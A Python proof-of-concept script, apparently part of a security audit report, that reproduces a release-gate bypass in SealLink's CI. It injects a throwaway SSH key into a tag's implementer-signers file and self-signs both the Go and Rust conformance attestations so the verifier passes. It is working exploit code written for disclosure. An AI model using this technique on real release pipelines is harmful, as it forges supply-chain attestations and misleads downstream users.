#!/usr/bin/env python3
"""PoC B-04 [BLOCKER]: D21-FIX-30 Unified RC/Final Conformance Gate Bypass —
  (A) Untrusted Tag-Controlled conformance/implementer-signers in Both release.yml & deploy-site.yml;
  (B) Single SSH Key / Single Principal Allowed to Attest BOTH 'go' AND 'rust' in tools/verify_rc1_gate.py.

Target: SealLink v1.0.0-draft.21 @ commit bd4e015af0be5502baa41aeaeeb1e22023d1cf54
Root Cause:
  1. .github/workflows/release.yml:90-95 & .github/workflows/deploy-site.yml:53-62, 146-151:
     Both workflows stage `ALLOWED_SIGNERS` from `origin/main` into `${RUNNER_TEMP}/ALLOWED_SIGNERS`
     and pass `--release-signers "${RUNNER_TEMP}/ALLOWED_SIGNERS"`, but NEITHER workflow stages
     `conformance/implementer-signers` from `origin/main` OR passes `--implementer-signers`!
     Consequently, `tools/verify_rc1_gate.py:296` falls back to `root / "conformance" / "implementer-signers"`
     inside the untrusted checked-out tag (`--root .`). A single compromised release tag signer can
     generate ONE throwaway SSH key (disjoint from `ALLOWED_SIGNERS`), commit it into
     `conformance/implementer-signers` inside the tag, self-sign both `go` and `rust` attestations,
     and pass BOTH `release.yml` and `deploy-site.yml` with ZERO independent Go or Rust implementers!
  2. tools/verify_rc1_gate.py:370-410:
     Even when `conformance/implementer-signers` IS trusted and pinned via `--implementer-signers`,
     `verify_rc1_gate.py` never checks that `go` and `rust` use distinct `attestation_principal`s
     OR disjoint SSH public keys! A single principal + single SSH key validly satisfies BOTH `go`
     and `rust` (and two principals sharing one SSH public key also pass).

Executes real `ssh-keygen -Y sign` and real `tools/verify_rc1_gate.py` subprocess invocations
matching the exact CLI arguments of `.github/workflows/release.yml:90-95` and
`.github/workflows/deploy-site.yml:146-151`.
Includes explicit POSITIVE EXPLOIT ASSERTIONS (Parts A & B) and NEGATIVE CONTROL (key reuse with ALLOWED_SIGNERS).
"""
from __future__ import annotations

import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import verify_rc1_gate as gate


def gen_ssh_key(path: Path) -> str:
    subprocess.run(
        ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(path)],
        check=True,
    )
    pub = path.with_suffix(".pub").read_text(encoding="utf-8").strip().split()
    return f"{pub[0]} {pub[1]}"


def ssh_sign(priv_key: Path, payload: bytes) -> str:
    with tempfile.TemporaryDirectory() as td:
        p = Path(td) / "msg.bin"
        p.write_bytes(payload)
        subprocess.run(
            ["ssh-keygen", "-q", "-Y", "sign", "-f", str(priv_key), "-n", gate.ATTESTATION_NAMESPACE, str(p)],
            check=True,
        )
        return Path(f"{p}.sig").read_text(encoding="utf-8")


def build_manifest(
    root: Path,
    tag: str,
    ndjson_path: Path,
    go_key: Path,
    go_princ: str,
    rust_key: Path,
    rust_princ: str,
) -> dict:
    norm_sha = gate.compute_normative_tree_sha256(root)
    vec_sha, suite_map = gate.compute_vectors_digests(root)
    live_sha = hashlib.sha256((root / "conformance/traces-regtest/observed-traces.json").read_bytes()).hexdigest()
    nd_bytes = ndjson_path.read_bytes()
    nd_sha = hashlib.sha256(nd_bytes).hexdigest()
    total = len(nd_bytes.splitlines())

    impls = []
    for lang, priv, princ in (("go", go_key, go_princ), ("rust", rust_key, rust_princ)):
        commit = "a" * 40 if lang == "go" else "b" * 40
        tc = "go1.23.0" if lang == "go" else "rustc 1.84.0"
        payload = gate.canonical_attestation_payload(
            tag=tag,
            language=lang,
            repo_commit=commit,
            toolchain=tc,
            total_cases=total,
            canonical_ndjson_sha256=nd_sha,
            normative_tree_sha256=norm_sha,
            vectors_tree_sha256=vec_sha,
            live_traces_sha256=live_sha,
        )
        impls.append(
            {
                "language": lang,
                "status": "pass",
                "repo_commit": commit,
                "toolchain": tc,
                "total_cases": total,
                "canonical_ndjson_sha256": nd_sha,
                "attestation_principal": princ,
                "attestation_sig": ssh_sign(priv, payload),
            }
        )
    return {
        "tag": tag,
        "normative_tree_sha256": norm_sha,
        "vectors_tree_sha256": vec_sha,
        "vector_suite_sha256": suite_map,
        "live_traces_sha256": live_sha,
        "implementations": impls,
    }


def make_tag_root(dst: Path) -> None:
    """Create a minimal copy of normative/conformance/vectors/spec trees from bd4e015."""
    for d in ("spec", "schemas", "registry", "profiles", "vectors", "conformance"):
        src = REPO_ROOT / d
        if src.exists():
            shutil.copytree(src, dst / d)


def main() -> None:
    # Verify workflow defect directly in committed workflow files on bd4e015!
    rel_yml = (REPO_ROOT / ".github/workflows/release.yml").read_text(encoding="utf-8")
    dep_yml = (REPO_ROOT / ".github/workflows/deploy-site.yml").read_text(encoding="utf-8")
    assert "verify_rc1_gate.py" in rel_yml and "--release-signers" in rel_yml
    assert "--implementer-signers" not in rel_yml, "release.yml unexpectedly passes --implementer-signers"
    assert "verify_rc1_gate.py" in dep_yml and "--release-signers" in dep_yml
    assert "--implementer-signers" not in dep_yml, "deploy-site.yml unexpectedly passes --implementer-signers"
    assert "origin/main:conformance/implementer-signers" not in dep_yml
    print("[WORKFLOW AUDIT] Confirmed: BOTH release.yml:90-95 and deploy-site.yml:53-62,146-151 omit --implementer-signers!")

    with tempfile.TemporaryDirectory() as td_s:
        td = Path(td_s)
        tag_root = td / "tagged-checkout"
        make_tag_root(tag_root)

        ndjson_p = td / "py.ndjson"
        ndjson_p.write_text('{"id":"v1","verdict":"ADMIT"}\n{"id":"v2","verdict":"REFUSE"}\n', encoding="utf-8")

        # Keys: release signer (in origin/main ALLOWED_SIGNERS) + attacker throwaway key + single pinned implementer key
        k_rel = td / "k_rel"
        k_throwaway = td / "k_throwaway"
        k_pinned_single = td / "k_pinned_single"
        pub_rel = gen_ssh_key(k_rel)
        pub_throwaway = gen_ssh_key(k_throwaway)
        pub_pinned = gen_ssh_key(k_pinned_single)

        staged_rel_signers = td / "ALLOWED_SIGNERS"
        staged_rel_signers.write_text(f"release-bot@seallink.org {pub_rel}\n", encoding="utf-8")

        # ---------------------------------------------------------------------
        # NEGATIVE CONTROL: Reusing a key from ALLOWED_SIGNERS is rejected!
        # ---------------------------------------------------------------------
        (tag_root / "conformance/implementer-signers").write_text(
            f"reused-rel@seallink.org {pub_rel}\n", encoding="utf-8"
        )
        m_neg = build_manifest(tag_root, "v1.0.0-rc1", ndjson_p, k_rel, "reused-rel@seallink.org", k_rel, "reused-rel@seallink.org")
        (tag_root / "conformance/independent-verification.json").write_text(json.dumps(m_neg, indent=2), encoding="utf-8")
        r_neg = subprocess.run(
            [
                sys.executable, "-I", str(REPO_ROOT / "tools/verify_rc1_gate.py"),
                "--skip-if-draft", "--tag", "v1.0.0-rc1",
                "--ndjson", str(ndjson_p), "--root", str(tag_root),
                "--release-signers", str(staged_rel_signers),
            ],
            capture_output=True, text=True,
        )
        print(f"[NEGATIVE CONTROL] Reused ALLOWED_SIGNERS key: rc={r_neg.returncode} | err={r_neg.stderr.strip().splitlines()[-1]}")
        assert r_neg.returncode != 0 and "MUST NOT reuse" in r_neg.stderr

        # ---------------------------------------------------------------------
        # POSITIVE EXPLOIT A (Workflow Trust-Anchor Bypass + Single-Key Self-Attestation):
        #   Exact CLI invocation from release.yml:90-95 and deploy-site.yml:146-151!
        #   A compromised release tag signer commits ONE fresh throwaway SSH key into
        #   tag's conformance/implementer-signers and self-signs BOTH go and rust for v1.0.0-rc1!
        # ---------------------------------------------------------------------
        (tag_root / "conformance/implementer-signers").write_text(
            f"rogue-throwaway@attacker.example {pub_throwaway}\n", encoding="utf-8"
        )
        m_a = build_manifest(
            tag_root, "v1.0.0-rc1", ndjson_p,
            k_throwaway, "rogue-throwaway@attacker.example",
            k_throwaway, "rogue-throwaway@attacker.example",
        )
        (tag_root / "conformance/independent-verification.json").write_text(json.dumps(m_a, indent=2), encoding="utf-8")
        r_a = subprocess.run(
            [
                sys.executable, "-I", str(REPO_ROOT / "tools/verify_rc1_gate.py"),
                "--skip-if-draft", "--tag", "v1.0.0-rc1",
                "--ndjson", str(ndjson_p), "--root", str(tag_root),
                "--release-signers", str(staged_rel_signers),
                # NOTE: --implementer-signers OMITTED — exact command in release.yml & deploy-site.yml!
            ],
            capture_output=True, text=True,
        )
        print(f"[POSITIVE EXPLOIT A] Tag-injected throwaway key (exact release.yml/deploy-site.yml CLI): rc={r_a.returncode}")
        print(f"                     stdout={r_a.stdout.strip()}")
        assert r_a.returncode == 0, f"Exploit A failed: {r_a.stderr}"

        # ---------------------------------------------------------------------
        # POSITIVE EXPLOIT B (Single-Key / Single-Principal Go+Rust Collusion):
        #   Even when --implementer-signers IS pinned externally from origin/main,
        #   verify_rc1_gate.py allows ONE principal + ONE SSH key to attest BOTH go & rust!
        # ---------------------------------------------------------------------
        staged_imp_signers = td / "pinned-implementer-signers"
        staged_imp_signers.write_text(
            f"single-implementer@example.org {pub_pinned}\n", encoding="utf-8"
        )
        m_b = build_manifest(
            tag_root, "v1.0.0", ndjson_p,
            k_pinned_single, "single-implementer@example.org",
            k_pinned_single, "single-implementer@example.org",
        )
        (tag_root / "conformance/independent-verification.json").write_text(json.dumps(m_b, indent=2), encoding="utf-8")
        summary_b = gate.verify_rc1_gate(
            tag="v1.0.0",
            ndjson_path=ndjson_p,
            root=tag_root,
            implementer_signers_path=staged_imp_signers,
            release_signers_path=staged_rel_signers,
        )
        print(f"[POSITIVE EXPLOIT B] Pinned --implementer-signers with 1 key attesting BOTH go & rust (v1.0.0): verified_principals={summary_b['verified_principals']}")
        assert summary_b["verified_principals"] == {
            "go": "single-implementer@example.org",
            "rust": "single-implementer@example.org",
        }
        print("B-04 REPRODUCED SUCCESSFULLY.")


if __name__ == "__main__":
    main()
